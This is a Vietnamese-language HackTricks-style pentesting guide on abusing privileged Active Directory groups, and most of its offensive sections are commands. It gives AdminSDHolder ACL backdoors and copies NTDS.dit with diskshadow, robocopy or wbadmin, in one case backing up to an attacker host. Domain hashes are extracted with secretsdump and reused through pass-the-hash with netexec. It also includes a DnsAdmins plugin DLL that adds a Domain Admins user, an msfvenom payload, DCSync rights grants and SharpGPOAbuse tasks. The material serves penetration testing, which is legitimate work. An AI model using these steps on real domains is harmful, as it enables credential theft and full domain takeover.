# <span class="translation-source-anchor" id="privileged-groups"></span>Các nhóm đặc quyền

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="well-known-groups-with-administration-privileges"></span>Các nhóm phổ biến có đặc quyền quản trị

- **Administrators**
- **Domain Admins**
- **Enterprise Admins**

## Account Operators

Nhóm này có quyền tạo tài khoản và nhóm không có quyền quản trị trong domain. Ngoài ra, nhóm này cho phép đăng nhập cục bộ vào Domain Controller (DC).

Để xác định các thành viên của nhóm này, hãy chạy lệnh sau:

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

Việc thêm người dùng mới được cho phép, cũng như đăng nhập cục bộ vào DC.<sup>[[1]](#references)</sup>

Một con đường có điều kiện từ quyền quản lý tài khoản đến quyền truy cập quản trị viên cục bộ là **một nhóm thông thường được ủy quyền đọc mật khẩu LAPS của một máy tính**. Hãy kiểm tra quyền ghi thành viên có hiệu lực đối với chính nhóm đó, xem nhóm có được bảo vệ hay không, và liệu một tài khoản mới hoặc tài khoản đang kiểm soát có thực sự có thể gia nhập nhóm hay không. Làm mới token của tài khoản trước khi kiểm tra quyền đọc LAPS của máy tính đích. Với Windows LAPS mã hóa, quyền đọc trong thư mục và quyền giải mã mật khẩu là hai yêu cầu riêng biệt; chỉ riêng tư cách thành viên nhóm hoặc tư cách thành viên Account Operators không xác lập được quyền nào trong hai quyền đó. Xem [phạm vi của Account Operators theo Microsoft](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups) và [việc ủy quyền Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory).

## <span class="translation-source-anchor" id="adminsdholder-group"></span>Nhóm AdminSDHolder

Danh sách kiểm soát truy cập (ACL) của nhóm **AdminSDHolder** rất quan trọng vì nó thiết lập quyền cho tất cả các "nhóm được bảo vệ" trong Active Directory, bao gồm cả các nhóm có đặc quyền cao. Cơ chế này bảo đảm an toàn cho các nhóm đó bằng cách ngăn chặn những thay đổi trái phép.

Kẻ tấn công có thể khai thác điều này bằng cách sửa đổi ACL của nhóm **AdminSDHolder**, cấp toàn quyền cho một người dùng thông thường. Điều này trên thực tế sẽ trao cho người dùng đó toàn quyền kiểm soát tất cả các nhóm được bảo vệ. Nếu quyền của người dùng này bị thay đổi hoặc xóa, chúng sẽ tự động được khôi phục trong vòng một giờ do thiết kế của hệ thống.<sup>[[14]](#references)</sup>

Tài liệu Windows Server gần đây vẫn coi một số nhóm operator tích hợp sẵn là các đối tượng **được bảo vệ** (`Account Operators`, `Backup Operators`, `Print Operators`, `Server Operators`, `Domain Admins`, `Enterprise Admins`, `Key Admins`, `Enterprise Key Admins`, v.v.). Tiến trình **SDProp** chạy trên **PDC Emulator** theo mặc định 60 phút một lần, đặt `adminCount=1` và vô hiệu hóa tính kế thừa trên các đối tượng được bảo vệ. Điều này hữu ích cho cả việc duy trì quyền truy cập lẫn việc tìm kiếm những người dùng từng có đặc quyền đã bị xóa khỏi một nhóm được bảo vệ nhưng vẫn giữ ACL không kế thừa.<sup>[[12]](#references)</sup>

Các lệnh để xem xét thành viên và sửa đổi quyền bao gồm:

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

```powershell
# Hunt users/groups that still have adminCount=1
Get-ADObject -LDAPFilter '(adminCount=1)' -Properties adminCount,distinguishedName |
  Select-Object distinguishedName
```

Có một script giúp đẩy nhanh quá trình khôi phục: [Invoke-ADSDPropagation.ps1](https://github.com/edemilliere/ADSI/blob/master/Invoke-ADSDPropagation.ps1).

Để biết thêm chi tiết, hãy truy cập [ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence).<sup>[[14]](#references)</sup>

## AD Recycle Bin

Khả năng xem các đối tượng đã bị xóa được kiểm soát bởi các quyền có hiệu lực trong thư mục; chỉ riêng tên nhóm không chứng minh được rằng danh tính hiện tại có thể liệt kê hoặc khôi phục một đối tượng. AD Recycle Bin phải được bật trước khi đối tượng bị xóa thì mới có thể khôi phục đầy đủ. Việc khôi phục cũng yêu cầu quyền Reanimate-Tombstones trên gốc của naming context, quyền đổi tên và quyền CREATE_CHILD trên container đích. [Hướng dẫn của Microsoft về Recycle Bin](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) và [các quy tắc cấp quyền khôi phục đối tượng đã xóa](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004) phân biệt rõ các điều kiện này. Một danh tính được cấp quyền đọc các đối tượng đã bị xóa có thể kiểm tra các bản ghi có khả năng tiết lộ thông tin nhạy cảm:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

Điều này hữu ích để **khôi phục các đường dẫn đặc quyền trước đây**. Các đối tượng đã bị xóa vẫn có thể để lộ `lastKnownParent`, `memberOf`, `sIDHistory`, `adminCount`, các SPN cũ hoặc DN của một nhóm có đặc quyền đã bị xóa mà sau này một người vận hành khác có thể khôi phục.

Các thuộc tính do ứng dụng định nghĩa cũng có thể lưu giữ thông tin xác thực cũ khi một đối tượng vẫn ở trạng thái đã bị xóa. Hãy xem đây là một hướng rà soát riêng: danh tính hiện tại phải được phép liệt kê đối tượng đã bị xóa **và** đọc thuộc tính đó, giá trị phải là thông tin xác thực có thể sử dụng được, và một principal vẫn đang hoạt động phải chấp nhận thông tin đó. Chỉ riêng tư cách thành viên nhóm hoặc tên của một tài khoản đã bị xóa không chứng minh được bất kỳ bước nào trong số đó; tránh in ra các giá trị thông tin xác thực khi liệt kê thông thường. [Tài liệu của Microsoft về Recycle Bin](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) mô tả việc bảo toàn thuộc tính sau khi xóa.

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects `
  -Properties samAccountName,lastKnownParent,memberOf,sIDHistory,adminCount,servicePrincipalName |
  Select-Object samAccountName,lastKnownParent,adminCount,sIDHistory,servicePrincipalName
```

### <span class="translation-source-anchor" id="reanimating-a-deleted-account-through-delegated-acls"></span>Khôi phục tài khoản đã bị xóa thông qua ACL được ủy quyền

Kết quả `WRITE` của một công cụ ACL đối với tài khoản đã bị xóa là một manh mối, không phải bằng chứng cho thấy mọi quyền khôi phục đều có hiệu lực.<sup>[[18]](#references)</sup> Hãy kiểm tra trực tiếp ACL và `lastKnownParent` của đối tượng đã bị xóa; các đường dẫn trong BloodHound có thể không bao gồm ACL của đối tượng đã bị xóa.<sup>[[19]](#references)</sup> Tài khoản được khôi phục có thể vẫn giữ hash mật khẩu, nhưng việc khôi phục không tiết lộ mật khẩu hoặc cấp quyền đặt lại mật khẩu. Việc xác thực vẫn cần thông tin đăng nhập hợp lệ.<sup>[[19]](#references)</sup>

Để liệt kê các tài khoản đã bị xóa nhưng bị ẩn và xác nhận quyền khôi phục từ Linux, hãy dùng `bloodyAD` với các LDAP control cho đối tượng đã được tái chế và liên kết đã bị vô hiệu hóa. Sau đó, khôi phục tài khoản đã chọn bằng `sAMAccountName` của tài khoản đó. Thay domain, host và định danh trong ví dụ bằng các giá trị của môi trường đang được đánh giá; xác minh DN đích và `lastKnownParent` trước khi ghi.<sup>[[19]](#references)</sup>

```bash
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get writable
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get object 'DC=example,DC=local' --attr nTSecurityDescriptor --resolve-sd | grep -i Reanimate-Tombstones
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065 --base 'CN=Deleted Objects,DC=example,DC=local' --filter '(sAMAccountName=*)' --attr sAMAccountName,lastKnownParent,objectSid
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' set restore target.user
```

### <span class="translation-source-anchor" id="domain-controller-access"></span>Quyền truy cập Domain Controller

Quyền truy cập các tệp trên DC bị hạn chế, trừ khi người dùng là thành viên của nhóm `Server Operators`; khi đó, mức quyền truy cập sẽ thay đổi.

### <span class="translation-source-anchor" id="privilege-escalation"></span>Leo thang đặc quyền

Có thể dùng `PsService` hoặc `sc` của Sysinternals để kiểm tra và thay đổi quyền đối với các dịch vụ. Chẳng hạn, nhóm `Server Operators` có toàn quyền kiểm soát một số dịch vụ, cho phép thực thi các lệnh tùy ý và leo thang đặc quyền:<sup>[[1]](#references)</sup>

```cmd
C:\> .\PsService.exe security AppReadiness
```

Lệnh này cho thấy `Server Operators` có toàn quyền truy cập, cho phép thao tác với các dịch vụ để nâng cao đặc quyền.

## Backup Operators

Tư cách thành viên trong `Backup Operators` có thể cấp `SeBackupPrivilege` và `SeRestorePrivilege` trên một máy, tùy thuộc vào chính sách cục bộ và phiên đăng nhập của máy đó. Kiểm tra **token có hiệu lực của tiến trình đang chạy các lệnh** bằng `whoami /groups` và `whoami /priv`: chỉ có tư cách thành viên không chứng minh được rằng `SeBackupPrivilege` có mặt và đã được bật. Nếu đặc quyền này có mặt nhưng bị vô hiệu hóa, có thể bật nó trong token đó; nếu nó không có mặt hoặc đã bị loại bỏ, các thao tác sao lưu này không thể sử dụng nó. `SeBackupPrivilege` hỗ trợ **đọc** dữ liệu được bảo vệ thông qua các API hỗ trợ sao lưu (ví dụ: `FILE_FLAG_BACKUP_SEMANTICS` hoặc `robocopy /B`); `SeRestorePrivilege` là một đặc quyền riêng dành cho các thao tác khôi phục/ghi. Việc liệt kê thư mục và sao chép thông thường không nhất thiết sử dụng cơ chế sao lưu.<sup>[[1]](#references)</sup>

Để liệt kê các thành viên của nhóm, hãy thực thi:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### <span class="translation-source-anchor" id="local-attack"></span>Tấn công cục bộ

Trên một máy mà token hiệu lực có `SeBackupPrivilege`, thao tác sao chép có hỗ trợ sao lưu sau đây có thể đọc một tệp được bảo vệ:

1. Nhập các thư viện cần thiết:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. Nếu đặc quyền có mặt nhưng đang bị vô hiệu hóa, hãy bật đặc quyền đó và xác minh trạng thái của nó trong tiến trình này:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. Sao chép một tệp từ một thư mục bị hạn chế, ví dụ:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### <span class="translation-source-anchor" id="ad-attack"></span>Tấn công AD

`NTDS.dit` là cơ sở dữ liệu Active Directory trên một **bộ điều khiển miền (DC)**. Cách này yêu cầu một token có quyền phù hợp trên DC và quyền truy cập vào volume chứa cơ sở dữ liệu; tư cách thành viên Backup Operators ở nơi khác không cấp quyền truy cập vào một DC cụ thể. Cơ sở dữ liệu đang hoạt động thường bị khóa, vì vậy hãy dùng một bản sao bóng có thể truy cập hoặc một phương tiện sao lưu khác trước khi sao chép cơ sở dữ liệu. Việc tạo hoặc cung cấp quyền truy cập vào bản sao bóng cũng phụ thuộc vào cấu hình VSS của máy chủ và quyền của người thực hiện. Ví dụ dưới đây giả định DC lưu `NTDS.dit` trên `C:` trong `\Windows\NTDS`; hãy điều chỉnh volume và đường dẫn nếu không đúng như vậy.

#### <span class="translation-source-anchor" id="using-diskshadowexe"></span>Sử dụng diskshadow.exe

1. Nếu được phép, hãy tạo và cung cấp quyền truy cập vào bản sao bóng của ổ `C:` trên DC dưới tên `F:`:

```cmd
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

2. Sao chép `NTDS.dit` từ bản sao bóng:

```cmd
mkdir C:\Tools
Copy-FileSeBackupPrivilege F:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

Ngoài ra, hãy dùng `robocopy` để sao chép tệp:

```cmd
robocopy /B F:\Windows\NTDS C:\Tools ntds.dit
```

3. Lưu hive `SYSTEM` của DC để trích xuất ngoại tuyến. `SAM` là cơ sở dữ liệu tài khoản cục bộ trên các hệ thống thành viên; hive `SAM` của DC không thể thay thế `NTDS.dit` và cũng không phải là nguồn chứa hash của tài khoản Administrator miền:

```cmd
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```

4. Chuyển `ntds.dit` và `SYSTEM.SAV` sang máy phân tích và trích xuất các hash của tài khoản miền. Thay vào đó, một hive `SAM` đã lưu từ hệ thống thành viên, cùng với hive `SYSTEM` tương ứng, sẽ cho ra các hash của tài khoản cục bộ:

```shell-session
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

5. Nếu đã lấy được hash của Administrator **miền** từ `NTDS.dit`, có thể kiểm tra xem hash đó có dùng được để xác thực với miền hay không. Hash của Administrator cục bộ từ `SAM.SAV` là một thông tin xác thực khác và không thể dùng để xác thực với tư cách Administrator của miền.<sup>[[11]](#references)</sup>

```bash
# Use the recovered domain Administrator NT hash to authenticate without the cleartext password
netexec winrm <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> -x "whoami"

# Or execute via SMB using an exec method
netexec smb <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> --exec-method smbexec -x cmd
```

#### <span class="translation-source-anchor" id="using-wbadminexe"></span>Sử dụng wbadmin.exe

1. Thiết lập hệ thống tệp NTFS cho máy chủ SMB trên máy của kẻ tấn công và lưu thông tin xác thực SMB vào bộ nhớ đệm trên máy mục tiêu.
2. Sử dụng `wbadmin.exe` để sao lưu hệ thống và trích xuất `NTDS.dit`:
   ```cmd
   net use X: \\<AttackIP>\sharename /user:smbuser password
   echo "Y" | wbadmin start backup -backuptarget:\\<AttackIP>\sharename -include:c:\windows\ntds
   wbadmin get versions
   echo "Y" | wbadmin start recovery -version:<date-time> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
   ```

Để xem phần minh họa thực tế, hãy xem [VIDEO MINH HỌA VỚI IPPSEC](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610s).

## DnsAdmins

Thành viên của nhóm **DnsAdmins** có thể lợi dụng đặc quyền của mình để tải một DLL tùy ý với đặc quyền SYSTEM trên máy chủ DNS, thường được lưu trữ trên Domain Controller. Khả năng này tạo ra tiềm năng khai thác đáng kể.

Để liệt kê các thành viên của nhóm DnsAdmins, hãy dùng:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

### <span class="translation-source-anchor" id="execute-arbitrary-dll-cve202140469"></span>Thực thi DLL tùy ý (CVE‑2021‑40469)

> [!NOTE]
> Lỗ hổng này cho phép thực thi mã tùy ý với đặc quyền SYSTEM trong dịch vụ DNS (thường chạy trên các DC). Lỗ hổng này đã được khắc phục vào năm 2021.

Các thành viên có thể khiến máy chủ DNS tải một DLL tùy ý (từ máy cục bộ hoặc một thư mục chia sẻ từ xa) bằng các lệnh như:

```bash
dnscmd [dc.computername] /config /serverlevelplugindll c:\path\to\DNSAdmin-DLL.dll
dnscmd [dc.computername] /config /serverlevelplugindll \\1.2.3.4\share\DNSAdmin-DLL.dll
An attacker could modify the DLL to add a user to the Domain Admins group or execute other commands with SYSTEM privileges. Example DLL modification and msfvenom usage:

# If dnscmd is not installed run from aprivileged PowerShell session:
Install-WindowsFeature -Name RSAT-DNS-Server -IncludeManagementTools
```

```c
// Modify DLL to add user
DWORD WINAPI DnsPluginInitialize(PVOID pDnsAllocateFunction, PVOID pDnsFreeFunction)
{
    system("C:\\Windows\\System32\\net.exe user Hacker T0T4llyrAndOm... /add /domain");
    system("C:\\Windows\\System32\\net.exe group \"Domain Admins\" Hacker /add /domain");
}
```

```bash
// Generate DLL with msfvenom
msfvenom -p windows/x64/exec cmd='net group "domain admins" <username> /add /domain' -f dll -o adduser.dll
```

Cần khởi động lại dịch vụ DNS (việc này có thể yêu cầu thêm quyền) để DLL được nạp:

```csharp
sc.exe \\dc01 stop dns
sc.exe \\dc01 start dns
```

Để biết thêm chi tiết về hướng tấn công này, hãy tham khảo ired.team.

#### Mimilib.dll

Cũng có thể sử dụng mimilib.dll để thực thi lệnh bằng cách sửa đổi nó để chạy các lệnh cụ thể hoặc reverse shell. [Xem bài viết này](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html) để biết thêm thông tin.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="wpad-record-for-mitm"></span>Bản ghi WPAD để thực hiện MitM

DnsAdmins có thể thao túng các bản ghi DNS để thực hiện tấn công Man-in-the-Middle (MitM) bằng cách tạo bản ghi WPAD sau khi vô hiệu hóa danh sách chặn truy vấn toàn cục. Có thể sử dụng các công cụ như Responder hoặc Inveigh để giả mạo và thu thập lưu lượng mạng.

### Event Log Readers
Các thành viên có thể truy cập nhật ký sự kiện và có khả năng tìm thấy thông tin nhạy cảm, chẳng hạn như mật khẩu ở dạng văn bản thuần hoặc chi tiết về việc thực thi lệnh:

```bash
# Get members and search logs for sensitive information
Get-NetGroupMember -Identity "Event Log Readers" -Recurse
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
```

## <span class="translation-source-anchor" id="exchange-windows-permissions"></span>Quyền của Exchange trên Windows

Nhóm này có thể sửa đổi DACL trên đối tượng miền, từ đó có thể cấp quyền DCSync. Các kỹ thuật leo thang đặc quyền bằng cách khai thác nhóm này được trình bày chi tiết trong kho lưu trữ Exchange-AD-Privesc trên GitHub.

```bash
# List members
Get-NetGroupMember -Identity "Exchange Windows Permissions" -Recurse
```

Nếu bạn có thể hành động với tư cách là thành viên của nhóm này, cách lạm dụng điển hình là cấp cho một principal do kẻ tấn công kiểm soát các quyền sao chép cần thiết cho [DCSync](dcsync.md):

```bash
Add-DomainObjectAcl -TargetIdentity "DC=testlab,DC=local" -PrincipalIdentity attacker -Rights DCSync
Get-ObjectAcl -DistinguishedName "DC=testlab,DC=local" -ResolveGUIDs | ?{$_.IdentityReference -match 'attacker'}
```

Trước đây, **PrivExchange** kết hợp quyền truy cập hộp thư, việc ép Exchange xác thực và chuyển tiếp LDAP để đạt được cùng khả năng này. Ngay cả khi đường chuyển tiếp đó đã được giảm thiểu, việc trực tiếp là thành viên của `Exchange Windows Permissions` hoặc có quyền kiểm soát một máy chủ Exchange vẫn là con đường có giá trị cao để giành quyền sao chép miền.

## <span class="translation-source-anchor" id="hyper-v-administrators"></span>Quản trị viên Hyper-V

Quản trị viên Hyper-V có toàn quyền truy cập Hyper-V; quyền này có thể bị khai thác để giành quyền kiểm soát các Domain Controller chạy dưới dạng máy ảo. Việc này bao gồm sao chép các DC đang hoạt động và trích xuất hash NTLM từ tệp NTDS.dit.

### <span class="translation-source-anchor" id="exploitation-example"></span>Ví dụ khai thác

Trong thực tế, cách lạm dụng thường là **truy cập ngoại tuyến vào đĩa/checkpoint của DC** chứ không phải các thủ thuật LPE cũ ở cấp máy chủ. Khi có quyền truy cập vào máy chủ Hyper-V, người thực hiện có thể tạo checkpoint hoặc xuất một Domain Controller chạy dưới dạng máy ảo, gắn VHDX và trích xuất `NTDS.dit`, `SYSTEM` cùng các bí mật khác mà không cần đụng đến LSASS bên trong máy ảo khách:

```bash
# Host-side enumeration
Get-VM
Get-VHD -VMId <vm-guid>

# After exporting or checkpointing the DC, mount the disk read-only
Mount-VHD -Path 'C:\HyperV\Virtual Hard Disks\DC01.vhdx' -ReadOnly
```

Từ đó, dùng lại quy trình dành cho `Backup Operators` để sao chép `Windows\NTDS\ntds.dit` và các hive của registry khi hệ thống ngoại tuyến. Quy trình liên quan đến tệp sao lưu:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

## Group Policy Creators Owners	

Nhóm này cho phép các thành viên tạo Group Policy trong domain. Tuy nhiên, các thành viên không thể áp dụng Group Policy cho người dùng hoặc nhóm, hay chỉnh sửa các GPO hiện có.

Điểm quan trọng là **người tạo trở thành chủ sở hữu của GPO mới** và thường có đủ quyền để chỉnh sửa GPO đó về sau. Vì vậy, nhóm này đáng chú ý khi bạn có thể:

- tạo một GPO độc hại và thuyết phục quản trị viên liên kết nó với một OU/domain mục tiêu
- chỉnh sửa một GPO do bạn tạo đã được liên kết ở một vị trí hữu ích
- lợi dụng một quyền được ủy quyền khác cho phép bạn liên kết GPO, trong khi tư cách thành viên nhóm này cho phép bạn chỉnh sửa GPO

Trong thực tế, việc lợi dụng quyền này thường là thêm một **Immediate Task**, **startup script**, thay đổi **local admin membership** hoặc **user rights assignment** thông qua các tệp chính sách lưu trong SYSVOL.<sup>[[3]](#references)[[4]](#references)[[13]](#references)[[16]](#references)</sup>

```bash
# Example with SharpGPOAbuse: add an immediate task that executes as SYSTEM
SharpGPOAbuse.exe --AddImmediateTask --TaskName "HT-Task" --Author TESTLAB\\Administrator --Command "cmd.exe" --Arguments "/c whoami > C:\\Windows\\Temp\\gpo.txt" --GPOName "Security Update"
```

Nếu chỉnh sửa GPO thủ công thông qua `SYSVOL`, hãy nhớ rằng chỉ thay đổi đó thôi là chưa đủ: `versionNumber`, `GPT.ini` và đôi khi cả `gPCMachineExtensionNames` cũng phải được cập nhật, nếu không các máy khách sẽ bỏ qua lần làm mới chính sách.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="organization-management"></span>Quản lý Tổ chức

Trong các môi trường triển khai **Microsoft Exchange**, một nhóm đặc biệt có tên **Organization Management** nắm giữ những khả năng đáng kể. Nhóm này có đặc quyền **truy cập hộp thư của tất cả người dùng trong domain** và có **toàn quyền kiểm soát Đơn vị Tổ chức (OU) 'Microsoft Exchange Security Groups'**. Quyền kiểm soát này bao gồm nhóm **`Exchange Windows Permissions`**, vốn có thể bị khai thác để leo thang đặc quyền.

### <span class="translation-source-anchor" id="privilege-exploitation-and-commands"></span>Khai thác Đặc quyền và Lệnh

#### Print Operators

Các thành viên của nhóm **Print Operators** được cấp một số đặc quyền, bao gồm **`SeLoadDriverPrivilege`**, cho phép họ **đăng nhập cục bộ vào Domain Controller**, tắt máy đó và quản lý máy in. Để khai thác những đặc quyền này, đặc biệt khi **`SeLoadDriverPrivilege`** không hiển thị trong ngữ cảnh chưa được nâng quyền, cần phải vượt qua User Account Control (UAC).<sup>[[1]](#references)</sup>

Để liệt kê các thành viên của nhóm này, hãy dùng lệnh PowerShell sau:

```bash
Get-NetGroupMember -Identity "Print Operators" -Recurse
```

Trên Domain Controller, nhóm này nguy hiểm vì Domain Controller Policy mặc định cấp **`SeLoadDriverPrivilege`** cho `Print Operators`. Nếu có được token đặc quyền của một thành viên trong nhóm này, bạn có thể bật đặc quyền đó và nạp một driver đã được ký nhưng có lỗ hổng để nâng quyền lên kernel/SYSTEM.<sup>[[2]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)[[17]](#references)</sup> Để biết chi tiết về cách xử lý token, hãy xem [Access Tokens](../windows-local-privilege-escalation/access-tokens.md).

#### Remote Desktop Users

Các thành viên của nhóm này được cấp quyền truy cập vào máy tính qua Remote Desktop Protocol (RDP). Có thể dùng các lệnh PowerShell để liệt kê những thành viên này:

```bash
Get-NetGroupMember -Identity "Remote Desktop Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Desktop Users"
```

Bạn có thể tìm hiểu sâu hơn về cách khai thác RDP trong các tài liệu chuyên biệt về pentesting.

#### <span class="translation-source-anchor" id="remote-management-users"></span>Người dùng quản lý từ xa

Các thành viên có thể truy cập PC qua **Windows Remote Management (WinRM)**. Có thể liệt kê các thành viên này bằng cách:

```bash
Get-NetGroupMember -Identity "Remote Management Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Management Users"
```

Đối với các kỹ thuật khai thác liên quan đến **WinRM**, cần tham khảo tài liệu chuyên biệt.

#### Server Operators

Nhóm này có quyền thực hiện nhiều thao tác cấu hình trên Domain Controllers, bao gồm quyền sao lưu và khôi phục, thay đổi thời gian hệ thống và tắt hệ thống.<sup>[[1]](#references)</sup> Để liệt kê các thành viên, sử dụng lệnh sau:

```bash
Get-NetGroupMember -Identity "Server Operators" -Recurse
```

Trên các Domain Controller, nhóm `Server Operators` thường được cấp đủ quyền để **cấu hình lại hoặc khởi động/dừng các dịch vụ** và cũng nhận được `SeBackupPrivilege`/`SeRestorePrivilege` thông qua chính sách DC mặc định. Trên thực tế, điều này khiến họ trở thành cầu nối giữa **việc lạm dụng quyền điều khiển dịch vụ** và **việc trích xuất NTDS**:

```cmd
sc.exe \\dc01 query
sc.exe \\dc01 qc <service>
.\PsService.exe security <service>
```

Không liệt kê được các dịch vụ không có nghĩa là không thể truy cập một **dịch vụ đã biết**. Service Control Manager kiểm tra `SC_MANAGER_ENUMERATE_SERVICE` để liệt kê, tách biệt với `SC_MANAGER_CONNECT`; khi mở một dịch vụ theo tên, hệ thống kiểm tra các quyền của chính dịch vụ đó, bao gồm `SERVICE_CHANGE_CONFIG` và `SERVICE_START`. Hãy kiểm tra token có hiệu lực và ACL của dịch vụ đó ngay cả khi lệnh `sc.exe query` thông thường thất bại. Chỉ có quyền thay đổi cấu hình thì mới là một khả năng cần xem xét: danh tính chạy dịch vụ, quyền khởi động/dừng và một cơ chế kích hoạt có thể sử dụng được vẫn quyết định liệu có thể chuyển sang mức đặc quyền cao hơn hay không. Xem [tài liệu tham khảo của Microsoft về quyền truy cập dịch vụ](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Nếu ACL của một dịch vụ cấp cho nhóm này quyền thay đổi/khởi động, hãy trỏ dịch vụ tới một lệnh tùy ý, khởi động dịch vụ dưới danh tính `LocalSystem`, rồi khôi phục `binPath` ban đầu. Nếu quyền điều khiển dịch vụ bị hạn chế, hãy quay lại các kỹ thuật dành cho `Backup Operators` ở trên để sao chép `NTDS.dit`.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [ired.team – Tài khoản đặc quyền và đặc quyền của token](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [2] [Tarlogic – Lạm dụng SeLoadDriverPrivilege để leo thang đặc quyền](https://www.tarlogic.com/en/blog/abusing-seloaddriverprivilege-for-privilege-escalation/)
- [3] [harmj0y – Lạm dụng quyền GPO](https://blog.harmj0y.net/redteaming/abusing-gpo-permissions/)
- [4] [rastamouse – Lạm dụng GPO, phần 1 (Internet Archive)](https://web.archive.org/web/20190416075109/https://rastamouse.me/2019/01/gpo-abuse-part-1/)
- [5] [killswitch-GUI – HotLoad-Driver (ntloaddriver.cpp)](https://github.com/killswitch-GUI/HotLoad-Driver/blob/master/NtLoadDriver/EXE/NtLoadDriver-C%2B%2B/ntloaddriver.cpp#L13)
- [6] [tandasat – ExploitCapcom](https://github.com/tandasat/ExploitCapcom)
- [7] [TarlogicSecurity – EoPLoadDriver (eoploaddriver.cpp)](https://github.com/TarlogicSecurity/EoPLoadDriver/blob/master/eoploaddriver.cpp)
- [8] [FuzzySecurity – Capcom-Rootkit (Capcom.sys)](https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys)
- [9] [SpecterOps – Hướng dẫn về GPO và OU dành cho red teamer](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e)
- [10] [Microsoft Learn – Hàm ZwLoadDriver](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver)
- [11] [HTB: Baby — LDAP ẩn danh → Password Spray → SeBackupPrivilege → Domain Admin](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)
- [12] [Microsoft Learn – Phụ lục C: Các tài khoản và nhóm được bảo vệ trong Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)
- [13] [WithSecure Labs – SharpGPOAbuse](https://labs.withsecure.com/tools/sharpgpoabuse)
- [14] [ired.team – Cách lạm dụng và cài backdoor vào AdminSDHolder để duy trì quyền Domain Admin](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [15] [Lab of a Penetration Tester – Lạm dụng đặc quyền DnsAdmins để leo thang trong Active Directory](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)
- [16] [BloodHound – Thông tin về việc lạm dụng cạnh GenericAll](https://bloodhound.specterops.io/resources/edges/generic-all)
- [17] [Undocumented NT Internals – Hàm NtLoadDriver (Internet Archive)](https://web.archive.org/web/20200313000124/http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FExecutable%20Images%2FNtLoadDriver.html)
- [18] [MS-ADTS - Các quy tắc cấp quyền khôi phục đối tượng đã xóa](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)
- [19] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../banners/hacktricks-training.md}}
